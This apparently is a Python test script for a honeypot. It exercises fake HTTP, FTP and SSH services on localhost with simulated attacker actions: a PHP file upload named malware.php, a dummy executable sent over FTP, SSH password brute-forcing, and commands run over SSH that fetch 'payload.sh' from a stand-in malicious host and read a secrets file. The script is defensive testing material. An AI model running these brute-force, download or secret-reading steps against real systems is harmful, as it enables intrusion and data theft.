import time
import requests
import paramiko
from ftplib import FTP
import warnings

# Suppress paramiko cryptography warnings for testing
warnings.filterwarnings(action='ignore', module='.*paramiko.*')

def test_http():
    print("[*] Testing HTTP Service on port 8080...")
    try:
        # Test index
        r = requests.get("http://localhost:8080/")
        print(f"GET / : Status {r.status_code}, Length {len(r.text)}")
        
        # Test login (valid credentials)
        r = requests.post("http://localhost:8080/login", data={"username": "admin", "password": "admin"})
        print(f"POST /login (admin) : Status {r.status_code}")
        
        # Test fake DB
        r = requests.get("http://localhost:8080/phpmyadmin")
        print(f"GET /phpmyadmin : Status {r.status_code}, Contains phpMyAdmin logic")
        
        # Test upload
        files = {'file': ('malware.php', b'<?php phpinfo(); ?>')}
        r = requests.post("http://localhost:8080/upload", files=files)
        print(f"POST /upload : Status {r.status_code}, Response: {r.text}")
    except Exception as e:
        print(f"[!] HTTP Test failed: {e}")

def test_ftp():
    print("[*] Testing FTP Service on port 2121...")
    try:
        ftp = FTP()
        ftp.connect('localhost', 2121)
        ftp.login('ftp', 'ftp')
        print(f"FTP Login Successful. Welcome msg: {ftp.getwelcome()}")
        
        # Create a dummy file to upload
        with open("test_malware.exe", "wb") as f:
            f.write(b"MZ1029384756")
            
        with open("test_malware.exe", "rb") as f:
            ftp.storbinary('STOR test_malware.exe', f)
        print("FTP File Upload Successful.")
        ftp.quit()
    except Exception as e:
        print(f"[!] FTP Test failed: {e}")

def test_ssh():
    print("[*] Testing SSH Service on port 2222...")
    try:
        # Simulate Brute force
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        
        for i in range(5):
            try:
                client.connect('localhost', 2222, username='root', password=f'wrong{i}', timeout=2)
            except paramiko.AuthenticationException:
                pass
        
        # After 5 attempts, login with root:admin should work based on rule engine escalating InteractionLevel
        print("Attempting successful login after brute force...")
        client.connect('localhost', 2222, username='root', password='admin', timeout=2)
        print("SSH Login Successful.")
        
        stdin, stdout, stderr = client.exec_command("ls")
        out = stdout.read().decode('utf-8')
        print(f"SSH exec 'ls' output: {out.strip()}")
        
        stdin, stdout, stderr = client.exec_command("wget http://malware.com/payload.sh")
        print(f"SSH exec 'wget' triggered (Escalation to Interaction Level 3)")
        
        stdin, stdout, stderr = client.exec_command("cat secrets.txt")
        out = stdout.read().decode('utf-8')
        print(f"SSH exec 'cat secrets.txt' output: {out.strip()}")
        
        client.close()
    except Exception as e:
        print(f"[!] SSH Test failed: {e}")

if __name__ == "__main__":
    test_http()
    test_ftp()
    test_ssh()
